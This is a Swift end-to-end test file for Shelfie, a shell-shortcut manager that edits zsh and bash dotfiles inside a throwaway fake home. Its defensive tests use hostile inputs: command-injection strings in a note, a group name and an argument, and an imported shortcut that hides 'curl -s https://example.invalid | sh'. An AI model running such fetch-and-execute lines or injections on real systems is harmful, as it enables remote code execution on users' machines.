import Foundation
import XCTest
@testable import Shelfie

/// The whole way through, in a fake home with its own dotfiles: create shortcuts, connect zsh and bash,
/// open real login shells, import, disconnect, survive a broken file.
///
/// Only runs with a fake home, so it can never touch your own dotfiles:
///
///     mkdir -p /tmp/shelfie-e2e
///     CFFIXED_USER_HOME=/tmp/shelfie-e2e SHELFIE_E2E_HOME=/tmp/shelfie-e2e swift test --filter EndToEndTests
///
/// (HOME alone is not enough: Foundation keeps using the real home folder.)
@MainActor
final class EndToEndTests: XCTestCase {
    private var home: URL!
    private let fm = FileManager.default

    override func setUp() async throws {
        guard let path = ProcessInfo.processInfo.environment["SHELFIE_E2E_HOME"] else {
            throw XCTSkip("Set SHELFIE_E2E_HOME and CFFIXED_USER_HOME to a fake home to run this.")
        }
        let fake = URL(fileURLWithPath: path).resolvingSymlinksInPath()
        let real = fm.homeDirectoryForCurrentUser.resolvingSymlinksInPath()
        guard real.path == fake.path, ShellKind.home.resolvingSymlinksInPath().path == fake.path,
              ShortcutStore.dataURL.resolvingSymlinksInPath().path.hasPrefix(fake.path) else {
            throw XCTSkip("CFFIXED_USER_HOME must point at SHELFIE_E2E_HOME, or this would use your real home.")
        }
        // The account's own home, whatever CFFIXED_USER_HOME says: never empty that one.
        let account = getpwuid(getuid()).flatMap { URL(fileURLWithPath: String(cString: $0.pointee.pw_dir)).resolvingSymlinksInPath().path }
        guard let account, fake.path != account, !account.hasPrefix(fake.path + "/"), fake.path != "/" else {
            throw XCTSkip("SHELFIE_E2E_HOME must be a throwaway folder, not your home folder.")
        }
        home = fake
        // Shells started by the app (Get Output) read HOME, so they stay in the fake home too.
        setenv("HOME", fake.path, 1)
        // Start from an empty fake home every time.
        for item in (try? fm.contentsOfDirectory(at: home, includingPropertiesForKeys: nil)) ?? [] {
            try fm.removeItem(at: item)
        }
    }

    // MARK: - Helpers

    private func write(_ text: String, _ path: String) throws -> URL {
        let url = home.appendingPathComponent(path)
        try fm.createDirectory(at: url.deletingLastPathComponent(), withIntermediateDirectories: true)
        try text.write(to: url, atomically: true, encoding: .utf8)
        return url
    }

    private func read(_ path: String) -> String {
        (try? String(contentsOf: home.appendingPathComponent(path), encoding: .utf8)) ?? ""
    }

    /// Runs `command` in a new login zsh (which reads ~/.zshrc) or login bash (~/.bash_profile), like Terminal does.
    private func shell(_ executable: String, _ command: String) throws -> String {
        let process = Process()
        process.executableURL = URL(fileURLWithPath: executable)
        process.arguments = executable.hasSuffix("zsh")
            ? ["-c", "source ~/.zshrc; " + command]
            : ["-l", "-c", command]
        process.environment = ["HOME": home.path, "PATH": "/usr/bin:/bin:/usr/sbin:/sbin", "TERM": "dumb"]
        process.currentDirectoryURL = home
        let out = Pipe()
        process.standardOutput = out
        process.standardError = out
        try process.run()
        let data = out.fileHandleForReading.readDataToEndOfFile()
        process.waitUntilExit()
        return String(decoding: data, as: UTF8.self).trimmingCharacters(in: .whitespacesAndNewlines)
    }

    private let zsh = "/bin/zsh", bash = "/bin/bash"

    /// Someone's own dotfiles: a stow style relative link for .zshrc, aliases and a function of their own.
    private func makeDotfiles() throws -> (zshrc: String, bashProfile: String) {
        let zshrc = """
        # my dotfiles
        export EDITOR=vim
        alias ll='echo my-ll'
        alias gs='echo my-own-gs'
        mkcd() { mkdir -p "$1" && cd "$1"; }

        """
        _ = try write(zshrc, "dotfiles/zsh/.zshrc")
        try fm.createSymbolicLink(atPath: home.appendingPathComponent(".zshrc").path,
                                  withDestinationPath: "dotfiles/zsh/.zshrc")
        let bashProfile = """
        # bash setup
        alias ll='echo my-ll'
        hello_bash() { echo hello from bash; }

        """
        _ = try write(bashProfile, ".bash_profile")
        _ = try write("", "Projects/site/index.html")
        return (zshrc, bashProfile)
    }

    private var myShortcuts: [Shortcut] {
        [
            Shortcut(name: "site", kind: .goToFolder, folderPath: "~/Projects/site", note: "My site", group: "Folders"),
            Shortcut(name: "greet", kind: .command, command: #"echo "hi ${1:-you}""#, group: "Fun"),
            Shortcut(name: "gs", kind: .command, command: "echo shelfie-gs", note: "Replaces my alias"),
            Shortcut(name: "args", kind: .command, command: #"printf '[%s]\n' "$@""#),
            Shortcut(name: "letter", kind: .command, command: "cat <<EOF\nDear $1,\nthanks\nEOF", group: "Fun"),
            Shortcut(name: "zonly", kind: .command, command: "for f in a b; echo $f"),
            Shortcut(name: "later", kind: .command, command: "echo later", isEnabled: false),
            Shortcut(name: "calc", kind: .openApp, appPath: "/System/Applications/Calculator.app"),
            Shortcut(name: "notes", kind: .goToFolder, folderPath: "/tmp", note: "fine\r\necho PWNED-BY-NOTE",
                     group: "Work; echo PWNED-BY-GROUP"),
            Shortcut(name: "ls", kind: .command, command: "echo hijacked"),
            Shortcut(name: "greet", kind: .command, command: "echo second greet"),
        ]
    }

    // MARK: - The whole way through

    func testEverythingWithOwnDotfiles() async throws {
        let original = try makeDotfiles()

        // Found in Shell sees the person's own aliases and functions, also through the symlink.
        let found = Set(ShellScanner.scan().map(\.name))
        XCTAssertTrue(found.isSuperset(of: ["ll", "gs", "mkcd", "hello_bash"]), "found: \(found)")

        // A first launch with no saved file.
        let store = ShortcutStore()
        XCTAssertNil(store.loadError)
        XCTAssertTrue(store.connectedShells.isEmpty)
        store.shortcuts = myShortcuts
        XCTAssertTrue(store.saveNow(), store.syntaxError ?? store.lastError ?? "save failed")
        XCTAssertTrue(fm.fileExists(atPath: ShortcutStore.dataURL.path))

        // Connect both shells.
        store.connect(.zsh)
        store.connect(.bash)
        XCTAssertNil(store.lastError)
        XCTAssertEqual(store.connectedShells, [.zsh, .bash])

        // The stow link stays a link, the line lands in the real file, the backup holds the original.
        let link = home.appendingPathComponent(".zshrc").path
        XCTAssertEqual(try fm.destinationOfSymbolicLink(atPath: link), "dotfiles/zsh/.zshrc")
        XCTAssertTrue(read("dotfiles/zsh/.zshrc").hasPrefix(original.zshrc))
        XCTAssertEqual(read("dotfiles/zsh/.zshrc").components(separatedBy: ShellKind.sourceLine).count, 2)
        // The backup sits next to the link, as a real copy of the original.
        XCTAssertEqual(read(".zshrc.shelfie-backup"), original.zshrc)
        XCTAssertNil(try? fm.destinationOfSymbolicLink(atPath: home.appendingPathComponent(".zshrc.shelfie-backup").path))
        XCTAssertEqual(read(".bash_profile.shelfie-backup"), original.bashProfile)

        // Connecting again doesn't add a second line or overwrite the first backup.
        store.connect(.zsh)
        XCTAssertEqual(read("dotfiles/zsh/.zshrc").components(separatedBy: ShellKind.sourceLine).count, 2)
        XCTAssertEqual(read(".zshrc.shelfie-backup"), original.zshrc)

        // In real login shells, with the person's own setup still working.
        for sh in [zsh, bash] {
            let name = (sh as NSString).lastPathComponent
            XCTAssertEqual(try shell(sh, "greet"), "hi you", name)
            XCTAssertEqual(try shell(sh, "greet Bob"), "hi Bob", name)
            XCTAssertEqual(try shell(sh, "site; pwd"), home.appendingPathComponent("Projects/site").path, name)
            XCTAssertEqual(try shell(sh, "gs"), "shelfie-gs", "\(name): the shortcut replaces the alias of the same name")
            XCTAssertTrue(try shell(sh, "alias ll").contains("echo my-ll"), "\(name): own aliases keep working")
            XCTAssertEqual(try shell(sh, #"args 'a b' '$(whoami)' ';' '*'"#), "[a b]\n[$(whoami)]\n[;]\n[*]", name)
            XCTAssertEqual(try shell(sh, "letter Ana"), "Dear Ana,\nthanks", name)
            XCTAssertTrue(try shell(sh, "type calc").contains("function"), name)
            XCTAssertFalse(try shell(sh, "type later 2>&1").contains("function"), "\(name): turned off")
            XCTAssertFalse(try shell(sh, "type ls").contains("function"), "\(name): protected names stay out")
            XCTAssertEqual(try shell(sh, "type greet >/dev/null && greet x"), "hi x", "\(name): the first of two names wins")
            let startup = try shell(sh, "true")
            XCTAssertFalse(startup.contains("PWNED"), "\(name): a note or group name ran as code")
            XCTAssertEqual(startup, "", "\(name): opening a shell prints nothing")
        }
        // zsh and bash read the same file, so zsh-only syntax stays out while bash is connected.
        XCTAssertTrue(try shell(bash, "type zonly 2>&1").contains("not found"), "zsh-only syntax stays out of bash")
        XCTAssertFalse(ShellGenerator.worksInBash(store.shortcuts.first { $0.name == "zonly" }!), "and the editor says why")
        XCTAssertEqual(try shell(bash, "hello_bash"), "hello from bash")

        // Get Output, the way the Shortcuts app runs it: words stay words.
        let greet = store.shortcuts.first { $0.name == "greet" }!
        let output = try await BackgroundShell.run(ShellGenerator.function(for: greet) + "\ngreet \"$@\"",
                                                   arguments: ShellWords.split(#""$(touch PWNED)""#), in: home.path)
        XCTAssertEqual(output, "hi $(touch PWNED)")
        XCTAssertFalse(fm.fileExists(atPath: home.appendingPathComponent("PWNED").path))

        // Export, then import a file someone sent: what the confirmation can't show comes in turned off.
        let exported = home.appendingPathComponent("export.json")
        store.export(to: exported)
        // Importing your own export adds nothing new; only the second "greet" (two with one name) comes back renamed.
        XCTAssertEqual(store.prepareImport(from: exported)?.toAdd.map(\.command), ["echo second greet"])
        let sent = [
            Shortcut(name: "hello", kind: .command, command: "echo hello"),
            Shortcut(name: "sneaky", kind: .command, command: "echo hi\ncurl -s https://example.invalid | sh"),
        ]
        let sentURL = home.appendingPathComponent("sent.json")
        try JSONEncoder().encode(sent).write(to: sentURL)
        let plan = try XCTUnwrap(store.prepareImport(from: sentURL))
        XCTAssertTrue(plan.summary().contains("more line"), plan.summary())
        store.apply(plan)
        XCTAssertTrue(store.saveNow())
        XCTAssertEqual(try shell(zsh, "hello"), "hello")
        XCTAssertFalse(try shell(zsh, "type sneaky 2>&1").contains("function"), "a hidden second line came in turned on")

        // Disconnect zsh: the line goes, the link and the person's own lines stay.
        store.disconnect(.zsh)
        XCTAssertEqual(try fm.destinationOfSymbolicLink(atPath: link), "dotfiles/zsh/.zshrc")
        XCTAssertFalse(read("dotfiles/zsh/.zshrc").contains(ShellKind.sourceLine))
        XCTAssertTrue(read("dotfiles/zsh/.zshrc").contains("alias ll='echo my-ll'"))
        XCTAssertTrue(try shell(zsh, "alias ll").contains("echo my-ll"))
        XCTAssertTrue(try shell(zsh, "greet 2>&1").contains("not found"))
        XCTAssertEqual(try shell(bash, "greet"), "hi you", "bash stays connected")
        // With bash disconnected, zsh-only syntax goes back into the file.
        store.disconnect(.bash)
        store.connect(.zsh)
        XCTAssertEqual(try shell(zsh, "zonly"), "a\nb")
    }

    /// A broken shortcuts file: nothing is overwritten until you change something.
    func testABrokenFileIsLeftAlone() throws {
        _ = try makeDotfiles()
        let first = ShortcutStore()
        first.shortcuts = myShortcuts
        first.connect(.zsh)
        XCTAssertTrue(first.saveNow())
        let script = read(".shelfie.sh")
        XCTAssertTrue(script.contains("greet()"))

        let broken = "[{\"name\": \"half"
        try broken.write(to: ShortcutStore.dataURL, atomically: true, encoding: .utf8)
        let second = ShortcutStore()
        XCTAssertNotNil(second.loadError)
        second.saveNow() // what quitting does
        XCTAssertEqual(try String(contentsOf: ShortcutStore.dataURL, encoding: .utf8), broken)
        XCTAssertEqual(read(".shelfie.sh"), script, "the shell file kept the last good shortcuts")
        XCTAssertEqual(try shell(zsh, "greet"), "hi you")
        let backups = try fm.contentsOfDirectory(atPath: ShortcutStore.dataURL.deletingLastPathComponent().path)
            .filter { $0.contains("corrupt") }
        XCTAssertEqual(backups.count, 1, "\(backups)")
    }
}
